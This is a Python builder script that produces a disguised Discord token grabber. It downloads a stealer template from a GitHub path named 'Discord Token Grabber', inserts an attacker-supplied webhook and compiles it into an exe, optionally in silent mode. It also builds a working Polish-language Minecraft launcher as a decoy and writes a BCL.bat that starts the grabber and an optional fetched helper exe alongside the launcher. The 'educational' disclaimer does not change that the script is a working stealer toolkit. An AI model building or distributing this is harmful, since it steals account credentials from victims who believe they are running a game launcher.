# Disclaimer: This is only for entertainment and educational purposes.  
# I'm not responsible for what you do with it or any consequences.  
# Made by Vexi :3

import subprocess
import sys
import os
import time
import shutil
import requests
import asyncio
from colorama import *
import textwrap
import uuid
from pathlib import Path
init(autoreset=True)

LAUNCHER_SOURCE = r'''import json
import subprocess
import threading
import uuid
from pathlib import Path
import tkinter as tk
from tkinter import ttk, messagebox, simpledialog

try:
    import minecraft_launcher_lib
except ImportError:
    minecraft_launcher_lib = None

BASE_DIR = Path.home() / ".BCLaucher"
CLIENT_DIR = BASE_DIR / "minecraft"
CONFIG_FILE = BASE_DIR / "launcher.json"


def load_config():
    try:
        if CONFIG_FILE.exists():
            return json.loads(CONFIG_FILE.read_text(encoding="utf-8"))
    except Exception:
        pass
    return {}


def save_config(config):
    BASE_DIR.mkdir(parents=True, exist_ok=True)
    CONFIG_FILE.write_text(json.dumps(config, ensure_ascii=False, indent=2), encoding="utf-8")


class Launcher:
    def __init__(self, root):
        self.root = root
        self.config = load_config()
        self.username = tk.StringVar(value=self.config.get("username", "Twój nick"))
        self.version = tk.StringVar(value=self.config.get("version", ""))

        root.title("BCL Launcher")
        root.geometry("720x480")
        root.configure(bg="#15101f")

        tk.Label(root, text="BCL Launcher", bg="#15101f", fg="#ffffff",
                 font=("Segoe UI", 22, "bold")).pack(pady=20)

        form = tk.Frame(root, bg="#15101f")
        form.pack(fill="x", padx=30)

        tk.Label(form, text="Nick gracza", bg="#15101f", fg="#b9adc9").grid(row=0, column=0, sticky="w")
        nick = tk.Entry(form, textvariable=self.username, bg="#29203d", fg="#ffffff")
        nick.grid(row=1, column=0, sticky="ew", padx=(0, 10), pady=5, ipady=7)

        tk.Label(form, text="Wersja Minecraft", bg="#15101f", fg="#b9adc9").grid(row=0, column=1, sticky="w")
        self.combo = ttk.Combobox(form, textvariable=self.version, state="readonly")
        self.combo.grid(row=1, column=1, sticky="ew", padx=(0, 10), pady=5, ipady=4)
        self.combo.bind("<<ComboboxSelected>>", self.save_selection)

        self.play = tk.Button(form, text="GRAJ", bg="#9b67f7", fg="#ffffff",
                              relief="flat", command=self.start_game)
        self.play.grid(row=1, column=2, pady=5, ipady=8)

        tk.Button(form, text="ZMIEŃ NICK", bg="#29203d", fg="#ffffff",
                  relief="flat", command=self.edit_nickname).grid(row=2, column=0, sticky="w", pady=(2, 8), ipadx=10, ipady=5)
        form.columnconfigure(0, weight=1)
        form.columnconfigure(1, weight=1)

        self.status = tk.StringVar(value="Ładowanie wersji...")
        tk.Label(root, textvariable=self.status, bg="#15101f", fg="#b9adc9", anchor="w").pack(fill="x", padx=30)
        tk.Button(root, text="Odśwież wersje", command=self.load_versions,
                  bg="#29203d", fg="#ffffff", relief="flat").pack(pady=12, ipadx=12, ipady=5)

        nick.bind("<FocusOut>", lambda event: self.save_selection())
        threading.Thread(target=self.load_versions, daemon=True).start()

    def save_selection(self, event=None):
        self.config["username"] = self.username.get().strip()
        self.config["version"] = self.version.get().strip()
        try:
            save_config(self.config)
        except Exception:
            pass

    def load_versions(self):
        try:
            if minecraft_launcher_lib is None:
                self.root.after(0, lambda: self.status.set("Brak minecraft-launcher-lib."))
                return

            version_list = minecraft_launcher_lib.utils.get_version_list()
            releases = [v["id"] for v in version_list if v["type"] == "release"]
            snapshots = [v["id"] for v in version_list if v["type"] == "snapshot"]
            old = [v["id"] for v in version_list if v["type"] in ("old_beta", "old_alpha")]
            versions = list(dict.fromkeys(releases + snapshots + old))

            def apply_versions():
                self.combo["values"] = versions
                saved = self.config.get("version", "")
                self.version.set(saved if saved in versions else (versions[0] if versions else ""))
                self.save_selection()
                self.status.set(f"Załadowano {len(versions)} wersji")

            self.root.after(0, apply_versions)
        except Exception as exc:
            self.root.after(0, lambda: self.status.set(f"Nie udało się pobrać wersji: {exc}"))

    def start_game(self):
        username = self.username.get().strip()
        version_id = self.version.get().strip()
        if not username:
            messagebox.showerror("BCL", "Wpisz nick gracza.")
            return
        if not version_id:
            messagebox.showerror("BCL", "Wybierz wersję Minecraft.")
            return
        if minecraft_launcher_lib is None:
            messagebox.showerror("BCL", "Brak biblioteki minecraft-launcher-lib.")
            return

        self.save_selection()
        self.play.configure(state="disabled", text="PRACUJĘ...")
        threading.Thread(target=self.install_and_launch, args=(username, version_id), daemon=True).start()

    def install_and_launch(self, username, version_id):
        try:
            if not minecraft_launcher_lib.utils.is_version_valid(version_id, str(CLIENT_DIR)):
                minecraft_launcher_lib.install.install_minecraft_version(version_id, str(CLIENT_DIR))

            options = {
                "username": username,
                "uuid": str(uuid.uuid3(uuid.NAMESPACE_DNS, f"OfflinePlayer:{username}")),
                "token": "offline",
                "launcherName": "BCL",
                "launcherVersion": "1.0",
                "gameDirectory": str(CLIENT_DIR),
            }
            command = minecraft_launcher_lib.command.get_minecraft_command(version_id, str(CLIENT_DIR), options)
            subprocess.Popen(command, cwd=str(CLIENT_DIR))
            self.root.after(0, lambda: self.status.set(f"Uruchomiono Minecraft {version_id}"))
        except Exception as exc:
            self.root.after(0, lambda: self.status.set(f"Nie udało się uruchomić: {exc}"))
            self.root.after(0, lambda: messagebox.showerror("BCL", str(exc)))
        finally:
            self.root.after(0, lambda: self.play.configure(state="normal", text="GRAJ"))

    def edit_nickname(self):
        result = simpledialog.askstring("Twój nick", "Wpisz nick Minecraft (cracked/offline):",
                                        initialvalue=self.username.get(), parent=self.root)
        if result is not None:
            result = result.strip()
            if result:
                self.username.set(result)
                self.save_selection()

if __name__ == "__main__":
    BASE_DIR.mkdir(parents=True, exist_ok=True)
    root = tk.Tk()
    Launcher(root)
    root.mainloop()
'''


def build_minecraft_launcher(folder_path, helper_url=""):
    print(Fore.LIGHTGREEN_EX + "Building Minecraft launcher EXE." + Style.RESET_ALL)
    launcher_path = os.path.join(folder_path, "minecraft_launcher.py")
    workspace_source = os.path.join(os.path.dirname(os.path.abspath(__file__)), "minecraft_launcher.py")

    if os.path.isfile(workspace_source):
        shutil.copy2(workspace_source, launcher_path)
    else:
        with open(launcher_path, "w", encoding="utf-8") as f:
            f.write(textwrap.dedent(LAUNCHER_SOURCE))

    if helper_url:
        source_text = Path(launcher_path).read_text(encoding="utf-8")
        source_text = source_text.replace('HELPER_URL = ""', f'HELPER_URL = {helper_url!r}')
        Path(launcher_path).write_text(source_text, encoding="utf-8")

    subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade",
                    "pyinstaller", "minecraft-launcher-lib", "requests"], capture_output=True)

    result = subprocess.run([
        sys.executable, "-m", "PyInstaller", launcher_path,
        "--name", "BCL Launcher", "--onefile", "--noconsole", "--clean",
        "--distpath", folder_path,
        "--workpath", os.path.join(folder_path, "launcher_build"),
        "--specpath", folder_path,
    ], capture_output=True, text=True)

    for path in (
        launcher_path,
        os.path.join(folder_path, "BCL Launcher.spec"),
        os.path.join(folder_path, "launcher_build"),
    ):
        if os.path.isfile(path):
            os.remove(path)
        elif os.path.isdir(path):
            shutil.rmtree(path, ignore_errors=True)

    if result.returncode != 0:
        print(Fore.RED + f"Launcher PyInstaller error:\n{result.stderr}" + Style.RESET_ALL)
        return False

    print(Fore.LIGHTGREEN_EX + "Minecraft launcher EXE created." + Style.RESET_ALL)
    return True


def create_launcher_batch(directory, folder_path, main_exe_name):
    if not main_exe_name:
        return False

    desktop_directory = os.path.normpath(os.path.join(os.path.expanduser("~"), "Desktop"))
    downloads_directory = os.path.normpath(os.path.join(os.path.expanduser("~"), "Downloads"))
    directory = os.path.normpath(directory)

    if directory in (desktop_directory, downloads_directory):
        bat_directory = directory
    else:
        parent_directory = os.path.normpath(os.path.dirname(directory))
        bat_directory = parent_directory if parent_directory in (desktop_directory, downloads_directory) else directory

    relative_builds = os.path.relpath(folder_path, bat_directory).replace("/", "\\")
    bat_path = os.path.join(bat_directory, "BCL.bat")

    main_exe_full_path = os.path.join(folder_path, main_exe_name)
    launcher_exe_full_path = os.path.join(folder_path, "BCL Launcher.exe")
    helper_exe_full_path = os.path.join(folder_path, "BClauncher.exe")

    if not os.path.exists(main_exe_full_path):
        print(Fore.YELLOW + f"Nie znaleziono głównego EXE: {main_exe_name}" + Style.RESET_ALL)
    if not os.path.exists(launcher_exe_full_path):
        print(Fore.YELLOW + "Nie znaleziono BCL Launcher.exe" + Style.RESET_ALL)

    slash = chr(92)
    batch_content = "@echo off\r\nsetlocal\r\n"
    batch_content += f"start \"\" \"%~dp0{relative_builds}{slash}{main_exe_name}\"\r\n"
    batch_content += f"start \"\" \"%~dp0{relative_builds}{slash}BCL Launcher.exe\"\r\n"

    if os.path.exists(helper_exe_full_path):
        batch_content += f"start \"\" \"%~dp0{relative_builds}{slash}BClauncher.exe\"\r\n"

    batch_content += "exit /b 0\r\n"

    with open(bat_path, "w", encoding="utf-8", newline="") as bat_file:
        bat_file.write(batch_content)

    print(Fore.LIGHTGREEN_EX + f"BCL.bat created at: {bat_path}" + Style.RESET_ALL)
    return True


title = Fore.LIGHTRED_EX + """
B C L
B C L 
B C L
""" + Style.RESET_ALL

print(title)

menu = Fore.LIGHTRED_EX + """
[ 1 ] Build BCL
[ 0 ] Exit
""" + Style.RESET_ALL

async def main():
    print(menu)
    choice = int(input(Fore.CYAN + "Choose → " + Style.RESET_ALL))
    
    if choice == 1:
        file_name = input(Fore.CYAN + "What should the file be called? → " + Style.RESET_ALL)
        webhook = input(Fore.CYAN + "Enter your webhook url → " + Style.RESET_ALL)
        silent_mode = input(Fore.CYAN + "Enable silent mode? (y/n) → " + Style.RESET_ALL).strip().lower()
        helper_url = input(Fore.CYAN + "GitHub URL to BClauncher.exe (leave empty for settings) → " + Style.RESET_ALL).strip()

        template = r"https://raw.githubusercontent.com/vn4thyt/vnsyt/refs/heads/main/Stuff/Discord%20Token%20Grabber/ignore/template.py"
        source = requests.get(template).text

        if file_name.lower().endswith(".py") or file_name.lower().endswith(".pyw"):
            file_name = file_name.rsplit('.', 1)[0]

        if silent_mode == "y":
            file_name += ".pyw"
        else:
            file_name += ".py"
        
        try:
            print(Fore.LIGHTGREEN_EX + f"""
File name → {file_name}
Webhook → {webhook}
Silent mode → {silent_mode.upper()}
""" + Style.RESET_ALL)
            
            confirm = input(Fore.LIGHTGREEN_EX + f"Would you like to confirm these? (y/n) → " + Style.RESET_ALL).strip().lower()

            if confirm == "y":
                directory = os.path.dirname(os.path.abspath(__file__))

                print(Fore.LIGHTGREEN_EX + "Creating builds folder." + Style.RESET_ALL)
                folder_path = os.path.join(directory, 'Builds')
                os.makedirs(folder_path, exist_ok=True)
                print(Fore.LIGHTGREEN_EX + "Builds folder created." + Style.RESET_ALL)

                print(Fore.LIGHTGREEN_EX + "Creating file." + Style.RESET_ALL)
                file_path = os.path.join(folder_path, file_name)
                with open(file_path, 'w', encoding='utf-8') as f:
                    print(Fore.LIGHTGREEN_EX + "File created." + Style.RESET_ALL)
                    print(Fore.LIGHTGREEN_EX + "Writing file contents." + Style.RESET_ALL)
                    modified_source = source.replace("{placeholder_webhook}", webhook)
                    f.write(modified_source)
                    print(Fore.LIGHTGREEN_EX + "File contents written." + Style.RESET_ALL)       

                print(Fore.LIGHTGREEN_EX + "Installing pyinstaller." + Style.RESET_ALL)
                subprocess.run([sys.executable, "-m", "pip", "install", "pyinstaller"], capture_output=True)
                print(Fore.LIGHTGREEN_EX + "Pyinstaller installed." + Style.RESET_ALL)
                print(Fore.LIGHTGREEN_EX + "Waiting for pyinstaller." + Style.RESET_ALL)
                time.sleep(5)

                print(Fore.LIGHTGREEN_EX + "Converting file into exe." + Style.RESET_ALL)
                original_dir = os.getcwd()
                os.chdir(folder_path)
                result = subprocess.run([sys.executable, "-m", "PyInstaller", file_name, "--onefile", "--clean"], 
                                      capture_output=True, text=True)
                
                if result.returncode != 0:
                    print(Fore.RED + f"PyInstaller error: {result.stderr}" + Style.RESET_ALL)
                    os.chdir(original_dir)
                    return
                
                print(Fore.LIGHTGREEN_EX + "Converted file into exe." + Style.RESET_ALL)

                print(Fore.LIGHTGREEN_EX + "Doing some finishing touches." + Style.RESET_ALL)
                build_path = os.path.join(folder_path, 'build')
                dist_path = os.path.join(folder_path, 'dist')

                base_name = file_name.rsplit('.', 1)[0]
                exe_file_name = base_name + '.exe'
                spec_file_name = base_name + '.spec'
                
                exe_path = os.path.join(dist_path, exe_file_name)
                spec_file = os.path.join(folder_path, spec_file_name)

                if os.path.exists(exe_path):
                    final_exe_path = os.path.join(folder_path, exe_file_name)
                    shutil.move(exe_path, final_exe_path)
                    print(Fore.LIGHTGREEN_EX + f"Moved exe file to Builds folder!" + Style.RESET_ALL)
                
                if os.path.exists(file_path):
                    os.remove(file_path)
                    print(Fore.LIGHTGREEN_EX + f"Deleted original Python file!" + Style.RESET_ALL)
                
                if os.path.exists(spec_file):
                    os.remove(spec_file)
                    print(Fore.LIGHTGREEN_EX + f"Deleted .spec file!" + Style.RESET_ALL)
                
                if os.path.exists(build_path):
                    try:
                        shutil.rmtree(build_path)
                        print(Fore.LIGHTGREEN_EX + f"Deleted build folder" + Style.RESET_ALL)
                    except Exception as e:  
                        print(Fore.YELLOW + f"Failed to delete build folder: {e}" + Style.RESET_ALL)
                        print(Fore.YELLOW + "You may need to delete this folder manually." + Style.RESET_ALL)
                
                if os.path.exists(dist_path) and os.path.isdir(dist_path):
                    try:
                        shutil.rmtree(dist_path)
                        print(Fore.LIGHTGREEN_EX + f"Deleted dist folder" + Style.RESET_ALL)
                    except Exception as e:
                        print(Fore.YELLOW + f"Failed to delete dist folder: {e}" + Style.RESET_ALL)
                        print(Fore.YELLOW + "You may need to delete this folder manually." + Style.RESET_ALL)
                
                print(Fore.LIGHTGREEN_EX + "Finishing touches complete." + Style.RESET_ALL)
                os.chdir(original_dir)

                print(Fore.CYAN + f"BCL made.\nBCL file located at: {os.path.join(folder_path, exe_file_name)}" + Style.RESET_ALL)
                build_minecraft_launcher(folder_path, helper_url)

                create_launcher_batch(directory, folder_path, exe_file_name)
                
            else:
                print(Fore.LIGHTRED_EX + "Cya." + Style.RESET_ALL)
        except Exception as e:
            print(Fore.RED + f"Error creating BCL: {e}" + Style.RESET_ALL)
    
    elif choice == 0:
        print(Fore.LIGHTRED_EX + "Exiting..." + Style.RESET_ALL)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(Fore.RED + "\nInterrupted" + Style.RESET_ALL)
    except Exception as e:
        print(Fore.RED + f"Unexpected error: {e}" + Style.RESET_ALL)
        input("Press Enter to exit.")

# Launcher source is embedded below so this builder can run alone.